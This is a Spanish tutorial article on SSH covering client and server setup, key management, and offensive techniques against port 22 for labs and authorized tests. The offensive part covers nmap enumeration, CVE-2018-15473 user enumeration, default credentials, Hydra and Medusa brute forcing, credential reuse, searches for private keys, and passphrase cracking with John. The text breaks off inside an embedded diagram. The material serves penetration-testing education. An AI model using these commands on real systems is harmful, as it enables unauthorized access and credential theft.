---
title: "SSH: qué es, comandos, claves y ataques al puerto 22"
description: "SSH explicado: cómo conectarte, crear claves y túneles, y después enumeración, fuerza bruta y robo de claves en el puerto 22, más las defensas que activar."
image: /ssh.webp
draft: false
date: 2027-01-01
categories:
  - networking
subcategories:
  - porte
tags:
  - openssh
  - ssh-tunneling
featured: true
slug: ssh
keyword: ssh
ai_label: translated
---
**SSH es el protocolo que te permite controlar un ordenador a distancia con una conexión cifrada, normalmente por el puerto TCP 22.** Aquí encontrarás los comandos para usarlo en Linux, macOS y Windows, y después las técnicas para atacarlo en laboratorio, en CTF y en pruebas autorizadas, con las configuraciones que las frenan.

## ¿Qué es el protocolo SSH y cómo funciona?

SSH significa **Secure Shell**, «shell segura». Te da la terminal de otra máquina como si estuvieras sentado delante. Ha reemplazado a Telnet, que envía todo en claro, incluida la contraseña. Hoy sirve también para copiar archivos, publicar código en GitHub y hacer pasar otros servicios por un canal cifrado.

Del otro lado hay un programa a la escucha, `sshd`, normalmente en el puerto TCP 22. En cada conexión pasan siempre las mismas cosas, en este orden:

![La conexión SSH: primero el canal cifrado, después la prueba de quién eres](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDU2MiIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7c2VxdWVuY2UmcXVvdDssIFsmcXVvdDtUdSBQQyB8IFNlcnZpZG9yIFNTSCZxdW90OywgJnF1b3Q7MSAmZ3Q7IDIgfCBBYnJlIGxhIGNvbmV4acOzbiBwb3IgZWwgcHVlcnRvIDIyJnF1b3Q7LCAmcXVvdDsyICZndDsgMSB8IERpY2Ugc3UgdmVyc2nDs24sIGVuIGNsYXJvJnF1b3Q7LCAmcXVvdDsyICZndDsgMSB8IE11ZXN0cmEgc3UgY2xhdmUgcMO6YmxpY2EmcXVvdDssICZxdW90OzEgJmd0OyAyIHwgQWN1ZXJkYSBsYXMgY2xhdmVzIHkgY2lmcmEgZWwgY2FuYWwmcXVvdDssICZxdW90OzEgJmd0OyAyIHwgQ29tcHJ1ZWJhIHF1acOpbiBlcmVzIGNvbiBjb250cmFzZcOxYSBvIGNsYXZlJnF1b3Q7LCAmcXVvdDsyICZndDsgMSB8IEFicmUgbGEgdGVybWluYWwmcXVvdDtdXSI+CiAgPGRlZnM+CiAgICA8bWFya2VyIGlkPSJhcnJvdyIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmZmZmZiIvPgogICAgPC9tYXJrZXI+CiAgICA8bWFya2VyIGlkPSJhcnJvd1JlZCIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmMDEwMyIvPgogICAgPC9tYXJrZXI+CiAgPC9kZWZzPgogIDxyZWN0IHdpZHRoPSI1NjAiIGhlaWdodD0iNTYyIiBmaWxsPSIjNmIwMDAxIi8+CiAgPGxpbmUgeDE9IjE0NiIgeTE9Ijc1IiB4Mj0iMTQ2IiB5Mj0iNTUwIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMSIgc3Ryb2tlLWRhc2hhcnJheT0iNiw0Ii8+CiAgPGxpbmUgeDE9IjQxNCIgeTE9Ijc1IiB4Mj0iNDE0IiB5Mj0iNTUwIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMSIgc3Ryb2tlLWRhc2hhcnJheT0iNiw0Ii8+CiAgPHJlY3QgeD0iMTAyLjM2NCIgeT0iODkiIHdpZHRoPSIzNTUuMjcyIiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iMTExIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj4xLiBBYnJlIGxhIGNvbmV4acOzbiBwb3IgZWwgcHVlcnRvIDIyPC90ZXh0PgogIDxsaW5lIHgxPSIxNDYiIHkxPSIxMzgiIHgyPSI0MTAiIHkyPSIxMzgiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjE0MC40OTkiIHk9IjE2MiIgd2lkdGg9IjI3OS4wMDIiIGhlaWdodD0iMzUiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMjgwIiB5PSIxODQiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjIuIERpY2Ugc3UgdmVyc2nDs24sIGVuIGNsYXJvPC90ZXh0PgogIDxsaW5lIHgxPSI0MTQiIHkxPSIyMTEiIHgyPSIxNTAiIHkyPSIyMTEiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjE0Mi4wNCIgeT0iMjM1IiB3aWR0aD0iMjc1LjkyMSIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIyODAiIHk9IjI1NyIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+My4gTXVlc3RyYSBzdSBjbGF2ZSBww7pibGljYTwvdGV4dD4KICA8bGluZSB4MT0iNDE0IiB5MT0iMjg0IiB4Mj0iMTUwIiB5Mj0iMjg0IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSI5Ni41ODYiIHk9IjMwOCIgd2lkdGg9IjM2Ni44MjgiIGhlaWdodD0iMzUiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMjgwIiB5PSIzMzAiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjQuIEFjdWVyZGEgbGFzIGNsYXZlcyB5IGNpZnJhIGVsIGNhbmFsPC90ZXh0PgogIDxsaW5lIHgxPSIxNDYiIHkxPSIzNTciIHgyPSI0MTAiIHkyPSIzNTciIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjcwLjM5MjQiIHk9IjM4MSIgd2lkdGg9IjQxOS4yMTUiIGhlaWdodD0iNTgiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMjgwIiB5PSI0MDMiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjUuIENvbXBydWViYSBxdWnDqW4gZXJlcyBjb24gY29udHJhc2XDsWEgbzwvdGV4dD4KICA8dGV4dCB4PSIyODAiIHk9IjQyNiIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+Y2xhdmU8L3RleHQ+CiAgPGxpbmUgeDE9IjE0NiIgeTE9IjQ1MyIgeDI9IjQxMCIgeTI9IjQ1MyIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iMTgxLjEzNyIgeT0iNDc3IiB3aWR0aD0iMTk3LjcyNSIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIyODAiIHk9IjQ5OSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+Ni4gQWJyZSBsYSB0ZXJtaW5hbDwvdGV4dD4KICA8bGluZSB4MT0iNDE0IiB5MT0iNTI2IiB4Mj0iMTUwIiB5Mj0iNTI2IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIyMCIgeT0iMjQiIHdpZHRoPSIyNTIiIGhlaWdodD0iNTEiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjE0NiIgeT0iNTYuNSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyMCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmZmZmZiI+VHUgUEM8L3RleHQ+CiAgPHJlY3QgeD0iMjg4IiB5PSIyNCIgd2lkdGg9IjI1MiIgaGVpZ2h0PSI1MSIgcng9IjgiIGZpbGw9IiMwMDAwMDAiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIyIi8+CiAgPHRleHQgeD0iNDE0IiB5PSI1Ni41IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjIwIiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj5TZXJ2aWRvciBTU0g8L3RleHQ+Cjwvc3ZnPgo=)

Dos pasos interesan a quien ataca. La versión viaja antes del cifrado, así que cualquiera la puede leer. Y el cifrado no ayuda si la contraseña es débil o si la clave ha caído en manos equivocadas: casi todos los ataques de abajo pasan por ahí.

### ¿Cuál es la diferencia entre SSH y Telnet?

Telnet manda todo en claro y SSH lo cifra. Los demás nombres que suelen aparecer juntos hacen trabajos distintos:

| Nombre | Para qué sirve | Diferencia con SSH |
| --- | --- | --- |
| Telnet | Terminal a distancia, puerto 23 | Envía todo en claro. Si lo encuentras activo, desactívalo |
| SFTP | Copiar archivos | Viaja dentro de SSH: mismo puerto y mismas credenciales |
| TLS (el antiguo SSL) y HTTPS | Cifrar sitios y aplicaciones, normalmente en el puerto 443 | Protege el tráfico de un programa, no te da una terminal |
| VPN | Conectar tu dispositivo a una red entera | SSH te lleva a una sola máquina, o a un puerto con un túnel |
| RDP | Escritorio remoto de Windows, puerto 3389 | Muestra la pantalla, SSH solo el texto |

## Cómo conectar por SSH desde Linux, macOS y Windows

El comando ssh es el mismo en todas partes. Abre la terminal (en Windows sirve el símbolo del sistema o PowerShell) y escribe usuario, arroba, dirección:

```bash
ssh user@server

# Servidor en otro puerto
ssh -p 2222 user@server

# Ejecuta un comando y sale
ssh user@server id
```

La primera vez el cliente dice que no conoce el servidor y muestra su huella (un código que identifica la clave de la máquina). Compárala con la que te da quien administra el servidor y luego escribe `yes`. Si un día aparece `REMOTE HOST IDENTIFICATION HAS CHANGED`, la clave es distinta: o el servidor se ha reinstalado, o alguien se ha metido en medio. Verifica antes de borrar la antigua con `ssh-keygen -R <host>`.

### Instalar SSH en Ubuntu y activar el servidor

Para entrar en una máquina Ubuntu, en esa máquina tiene que estar funcionando el servidor:

```bash
sudo apt install openssh-server

# Comprueba la configuración antes de cada reinicio
sudo sshd -t
sudo systemctl restart ssh.service
```

`sshd -t` comprueba la configuración: si no responde nada, está bien escrita. Hazlo siempre antes de reiniciar, porque con un error el servidor puede no volver a arrancar y, si SSH es tu única vía, te quedas fuera. La configuración está en `/etc/ssh/sshd_config` y en los archivos dentro de `/etc/ssh/sshd_config.d/`.

### Activar el servidor SSH en Windows

Windows ya trae cliente y servidor OpenSSH. En Windows Server 2025 el servidor viene instalado y solo hay que iniciarlo; en las demás versiones primero tienes que añadir la característica **OpenSSH Server**. Desde PowerShell como administrador:

```powershell
Start-Service sshd
Set-Service -Name sshd -StartupType 'Automatic'
```

La segunda línea hace que arranque en cada encendido. Para administrar Windows sin SSH también existe WinRM en el puerto 5985.

## Claves SSH: crearlas con ssh-keygen y usarlas

Una clave SSH es un par de archivos. La **privada** se queda en tu ordenador, la **pública** (la que acaba en `.pub`) se copia en el servidor. En principio, quien tiene la privada entra sin conocer la contraseña de la cuenta.

```bash
# Crea el par
ssh-keygen -t ed25519

# Copia la clave pública en el servidor
ssh-copy-id user@server
```

Elige `ed25519`: es corta y rápida. RSA de 4096 bits solo hace falta con sistemas viejos que no la soportan. Cuando `ssh-keygen` pida la passphrase (una contraseña que protege el archivo), ponla: si alguien se lleva el archivo, todavía tendrá que adivinarla. `ssh-copy-id` añade la pública al archivo `~/.ssh/authorized_keys` del servidor, la lista de claves que pueden entrar.

Para GitHub el par es el mismo: pega el contenido de `id_ed25519.pub` en los ajustes de tu cuenta y luego prueba:

```bash
ssh -T git@github.com
```

Si te saluda con tu nombre de usuario, funciona. También dice que no ofrece una shell, y es normal.

### Claves SSH en Windows: ssh-keygen, PuTTY y PuTTYgen

En Windows lo más rápido es PowerShell: `ssh-keygen` ya está. Solo falta `ssh-copy-id`, así que la clave pública se copia así:

```powershell
ssh-keygen -t ed25519
type $env:USERPROFILE\.ssh\id_ed25519.pub | ssh user@server "cat >> .ssh/authorized_keys"
```

Si el servidor es otro Windows y el usuario es administrador, la clave va en `C:\ProgramData\ssh\administrators_authorized_keys`. Es un motivo habitual por el que «la clave está bien pero no entra».

**PuTTY** es el cliente con interfaz gráfica. **PuTTYgen** es el programa que crea sus claves, en un formato propio, con extensión `.ppk`. OpenSSH no lo lee, así que a veces hay que convertir. En PuTTYgen carga el archivo y expórtalo en formato OpenSSH desde el menú **Conversions**. En Linux basta con un comando:

```bash
# De PuTTY a OpenSSH
puttygen key.ppk -O private-openssh -o id_key

# De OpenSSH a PuTTY
puttygen id_key -o key.ppk
```

También sirve en las pruebas: un archivo `.ppk` encontrado en una carpeta compartida es una clave privada como cualquier otra.

### El archivo config para no volver a escribirlo todo

Con muchos servidores conviene el archivo `~/.ssh/config`. Con estas líneas basta con escribir `ssh web`:

```text
Host web
    HostName 10.10.10.10
    User admin
    Port 2222
    IdentityFile ~/.ssh/id_ed25519
```

En una prueba autorizada es uno de los primeros archivos que hay que leer en una máquina comprometida: indica a dónde puede ir el usuario y con qué clave.

### Clave SSH para GitHub y GitLab

Con una clave SSH descargas y subes código sin escribir la contraseña cada vez. Crea el par, haz que el agente (el programa que recuerda las claves abiertas) la tenga cargada y muestra la parte pública:

```bash
ssh-keygen -t ed25519 -C "you@example.com"

eval "$(ssh-agent -s)"
ssh-add ~/.ssh/id_ed25519

cat ~/.ssh/id_ed25519.pub
```

Copia la línea completa y pégala en tu cuenta:

- **GitHub**: foto de perfil, **Settings**, **SSH and GPG keys**, **New SSH key**.
- **GitLab**: avatar, **Edit profile**, **Access**, **SSH keys**, **Add new key**.

Luego prueba la conexión:

```bash
ssh -T git@github.com
ssh -T git@gitlab.com
```

Si la red en la que estás bloquea el puerto 22, GitHub también responde por el 443. Añade estas líneas a `~/.ssh/config`:

```text
Host github.com
    Hostname ssh.github.com
    Port 443
    User git
```

En una prueba de penetración pasa lo contrario: una clave encontrada en un servidor puede abrir los repositorios de la empresa. `ssh -T` con esa clave te indica a qué cuenta pertenece, antes incluso de descargar nada.

## Enumeración: qué te cuenta el puerto 22

La enumeración (recoger información antes de atacar) empieza por el banner, la línea con la que el servidor se presenta. Las pruebas con `127.0.0.1` de esta página provienen de un servidor de laboratorio nuestro, OpenSSH 9.6p1 en Ubuntu, a la escucha en el puerto 2222.

```bash
nc -vn 127.0.0.1 2222
```

```text
SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13.20
```

Aquí lees programa, versión y sistema. Ojo con la parte final: Ubuntu y Debian corrigen los fallos sin cambiar el número de versión de OpenSSH. Un «9.6p1» puede estar ya arreglado, así que compara la versión completa del paquete con los avisos de la distribución antes de escribir «vulnerable» en un informe.

Luego pregunta al servidor qué acepta. Las mismas comprobaciones se hacen con [Nmap](/es/articulos/nmap/) y con ssh-audit:

```bash
# Versión y claves del servidor
nmap -sV -sC -p 22 <IP>

# ¿SSH está oculto en otro puerto?
nmap -p- --open <IP>

# Métodos de acceso para un usuario
nmap -p 22 --script ssh-auth-methods --script-args="ssh.user=root" <IP>

# Algoritmos: primero la lista simple, después la valoración
nmap -p 22 --script ssh2-enum-algos <IP>
ssh-audit <IP>

# Clave pública del servidor
ssh-keyscan -t ed25519 <IP>
```

La respuesta que decide el paso siguiente es la de `ssh-auth-methods`:

```text
| ssh-auth-methods:
|   Supported authentication methods:
|     publickey
|     password
|_    keyboard-interactive
```

- **Hay `password`**: tiene sentido probar credenciales.
- **Solo hay `publickey`**: la fuerza bruta no sirve, hay que encontrar una clave.
- **Hay `keyboard-interactive`**: puede ser una contraseña normal o un segundo factor; lo descubres al intentar entrar.

Si `ssh-keyscan` devuelve la misma clave en dos direcciones, estás mirando la misma máquina o dos copias del mismo disco. Los algoritmos viejos que señala `ssh-audit` van al informe, pero por sí solos no dejan entrar a nadie.

### Descubrir usuarios válidos (CVE-2018-15473)

Hasta la versión 7.7 incluida, OpenSSH responde de forma distinta a una petición malformada si el usuario existe. Con una lista de nombres obtienes los reales, sin conocer ninguna contraseña. Metasploit tiene el módulo listo:

```text
msfconsole -q
use auxiliary/scanner/ssh/ssh_enumusers
set RHOSTS 10.10.10.10
set USER_FILE /usr/share/metasploit-framework/data/wordlists/unix_users.txt
run
```

Antes mete en la lista un nombre inventado: si el módulo dice que existe también ese, el resultado no vale. En las versiones corregidas los nombres se buscan en otra parte: web, correo, metadatos de los documentos.

## Credenciales predeterminadas y fuerza bruta de contraseñas

Hace falta un servidor que acepte `password`. Antes de la fuerza bruta (probar contraseñas una tras otra) prueba las de fábrica: bastan pocos intentos y no dejan un rastro de errores.

| Sistema | Usuario | Contraseña |
| --- | --- | --- |
| Raspberry Pi (imágenes antiguas) | `pi` | `raspberry` |
| Cisco | `cisco` | `cisco` |
| Máquinas de prueba Linux | `root` | `root`, `toor` |

Si no funciona, pasa a una lista. Hydra es la opción habitual, Medusa hace el mismo trabajo:

```bash
# Un usuario, muchas contraseñas
hydra -l admin -P passwords.txt -t 4 ssh://<IP>

# Lo mismo con Medusa
medusa -h <IP> -u admin -P passwords.txt -M ssh -t 4

# Alternativas
ncrack -p 22 --user root -P passwords.txt <IP>
legba ssh --username admin --password passwords.txt --target <IP>:22
```

Contra el laboratorio, con una lista de tres contraseñas, Hydra responde así:

```text
[2222][ssh] host: 127.0.0.1   login: lab   password: sunshine
1 of 1 target successfully completed, 1 valid password found
```

No te pases de `-t 4`: con muchos intentos juntos, muchos servidores cierran las conexiones y pierdes contraseñas buenas sin darte cuenta. Con una sola contraseña y muchos usuarios (`-L users.txt -p`) se habla de password spraying, que no bloquea cuentas individuales.

Las versiones recientes de OpenSSH tienen también un freno automático, **PerSourcePenalties**: rechazan durante un rato la dirección que se equivoca demasiadas veces, sin configurar nada. La 9.6 de nuestro laboratorio todavía no lo tiene. Si de repente el servidor deja de responderte solo a ti, el motivo suele ser este, o fail2ban.

### La misma contraseña en otras máquinas

Una credencial encontrada hay que probarla en el resto de la red incluida en la prueba: quien administra suele reutilizar la misma.

```bash
crackmapexec ssh <SUBNET> -u admin -p <PASSWORD> --continue-on-success
```

La marca `[+]` indica dónde funciona. CrackMapExec ya no se desarrolla: su sucesor es NetExec y el comando empieza por `netexec`. Las máquinas Unix antiguas pueden confiar unas en otras incluso sin contraseña, con rlogin en el puerto 513.

## Claves privadas robadas: encontrarlas, abrirlas, usarlas

Cuando el servidor acepta solo claves, hay que buscar una clave. Se encuentran en carpetas personales, copias de seguridad, repositorios Git y recursos compartidos abiertos, por ejemplo un FTP con acceso anónimo. Si ya tienes una shell en la máquina:

```bash
find / -name authorized_keys 2>/dev/null
find / -name "id_*" 2>/dev/null

# Archivos con cualquier nombre que contienen una clave privada
grep -lr "PRIVATE KEY" /home /root /opt /var 2>/dev/null
```

SSH-KeyHunter automatiza esta búsqueda. Con la clave en la mano, comprueba si está protegida y luego úsala:

```bash
chmod 600 id_rsa

# Imprime la clave pública solo si no hay passphrase
ssh-keygen -y -P '' -f id_rsa

ssh -i id_rsa user@server
```

`ssh-keygen -y` imprime la clave pública cuando la privada está libre; si no, responde `incorrect passphrase supplied`. Al final de la pública suele haber un comentario con un nombre y una máquina: es una buena pista sobre el nombre de usuario que conviene probar. Sin `chmod 600` el cliente ignora la clave porque otros usuarios podrían leerla:

```text
Permissions 0644 for 'id_lab' are too open.
This private key will be ignored.
```

Si hay passphrase, se intenta adivinarla en tu ordenador, sin tocar el servidor:

```bash
ssh2john id_rsa > id_rsa.hash
john --wordlist=/usr/share/wordlists/rockyou.txt id_rsa.hash
```

`ssh2john` convierte la clave en un hash (una huella a partir de la cual solo se puede intentar recuperar la contraseña) y John la compara con la lista. Con una passphrase larga y aleatoria no acabarás nunca, y en los registros del servidor no queda nada.

### De la clave a root: una cadena completa

En los CTF el puerto 22 casi siempre es el segundo paso, no el primero:

![Una cadena típica de CTF: la clave está en otro sitio, SSH abre la puerta, sudo lleva a root](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDYyMyIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7ZmxvdyZxdW90OywgWyZxdW90OyEgRlRQIGFuw7NuaW1vIHwgRW4gbGFzIGNvcGlhcyBkZSBzZWd1cmlkYWQgaGF5IHVuYSBjbGF2ZSBwcml2YWRhJnF1b3Q7LCAmcXVvdDshIFBhc3NwaHJhc2UgfCBKb2huIGxhIGVuY3VlbnRyYSBjb24gdW5hIGxpc3RhIGRlIHBhbGFicmFzJnF1b3Q7LCAmcXVvdDshIEFjY2VzbyBTU0ggfCBMYSBjbGF2ZSBhYnJlIGxhIHNlc2nDs24gZGUgdW4gdXN1YXJpbyBub3JtYWwmcXVvdDssICZxdW90OyEgc3VkbyBtYWwgY29uZmlndXJhZG8gfCBVbiBwcm9ncmFtYSBpbm9mZW5zaXZvIHNlIGVqZWN1dGEgY29tbyByb290JnF1b3Q7LCAmcXVvdDshIFJvb3QgfCBFc2UgcHJvZ3JhbWEgYWJyZSB1bmEgc2hlbGwmcXVvdDtdXSI+CiAgPGRlZnM+CiAgICA8bWFya2VyIGlkPSJhcnJvdyIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmZmZmZiIvPgogICAgPC9tYXJrZXI+CiAgICA8bWFya2VyIGlkPSJhcnJvd1JlZCIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmMDEwMyIvPgogICAgPC9tYXJrZXI+CiAgPC9kZWZzPgogIDxyZWN0IHdpZHRoPSI1NjAiIGhlaWdodD0iNjIzIiBmaWxsPSIjNmIwMDAxIi8+CiAgPHJlY3QgeD0iMjQiIHk9IjI0IiB3aWR0aD0iNTEyIiBoZWlnaHQ9IjgzIiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmYwMTAzIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSIyODAiIHk9IjYyIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjI0IiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmYwMTAzIj4xLiBGVFAgYW7Ds25pbW88L3RleHQ+CiAgPHRleHQgeD0iMjgwIiB5PSI4OCIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOSIgZm9udC13ZWlnaHQ9IjQwMCIgZmlsbD0iI2ZmZmZmZiI+RW4gbGFzIGNvcGlhcyBkZSBzZWd1cmlkYWQgaGF5IHVuYSBjbGF2ZSBwcml2YWRhPC90ZXh0PgogIDxsaW5lIHgxPSIyODAiIHkxPSIxMDciIHgyPSIyODAiIHkyPSIxNDUiIHN0cm9rZT0iI2ZmMDEwMyIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93UmVkKSIvPgogIDxyZWN0IHg9IjI0IiB5PSIxNDciIHdpZHRoPSI1MTIiIGhlaWdodD0iODMiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZjAxMDMiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iMTg1IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjI0IiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmYwMTAzIj4yLiBQYXNzcGhyYXNlPC90ZXh0PgogIDx0ZXh0IHg9IjI4MCIgeT0iMjExIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE5IiBmb250LXdlaWdodD0iNDAwIiBmaWxsPSIjZmZmZmZmIj5Kb2huIGxhIGVuY3VlbnRyYSBjb24gdW5hIGxpc3RhIGRlIHBhbGFicmFzPC90ZXh0PgogIDxsaW5lIHgxPSIyODAiIHkxPSIyMzAiIHgyPSIyODAiIHkyPSIyNjgiIHN0cm9rZT0iI2ZmMDEwMyIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93UmVkKSIvPgogIDxyZWN0IHg9IjI0IiB5PSIyNzAiIHdpZHRoPSI1MTIiIGhlaWdodD0iODMiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZjAxMDMiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iMzA4IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjI0IiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmYwMTAzIj4zLiBBY2Nlc28gU1NIPC90ZXh0PgogIDx0ZXh0IHg9IjI4MCIgeT0iMzM0IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE5IiBmb250LXdlaWdodD0iNDAwIiBmaWxsPSIjZmZmZmZmIj5MYSBjbGF2ZSBhYnJlIGxhIHNlc2nDs24gZGUgdW4gdXN1YXJpbyBub3JtYWw8L3RleHQ+CiAgPGxpbmUgeDE9IjI4MCIgeTE9IjM1MyIgeDI9IjI4MCIgeTI9IjM5MSIgc3Ryb2tlPSIjZmYwMTAzIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3dSZWQpIi8+CiAgPHJlY3QgeD0iMjQiIHk9IjM5MyIgd2lkdGg9IjUxMiIgaGVpZ2h0PSI4MyIgcng9IjgiIGZpbGw9IiMwMDAwMDAiIHN0cm9rZT0iI2ZmMDEwMyIgc3Ryb2tlLXdpZHRoPSIyIi8+CiAgPHRleHQgeD0iMjgwIiB5PSI0MzEiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjQiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZjAxMDMiPjQuIHN1ZG8gbWFsIGNvbmZpZ3VyYWRvPC90ZXh0PgogIDx0ZXh0IHg9IjI4MCIgeT0iNDU3IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE5IiBmb250LXdlaWdodD0iNDAwIiBmaWxsPSIjZmZmZmZmIj5VbiBwcm9ncmFtYSBpbm9mZW5zaXZvIHNlIGVqZWN1dGEgY29tbyByb290PC90ZXh0PgogIDxsaW5lIHgxPSIyODAiIHkxPSI0NzYiIHgyPSIyODAiIHkyPSI1MTQiIHN0cm9rZT0iI2ZmMDEwMyIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93UmVkKSIvPgogIDxyZWN0IHg9IjI0IiB5PSI1MTYiIHdpZHRoPSI1MTIiIGhlaWdodD0iODMiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZjAxMDMiIHN0cm9rZS1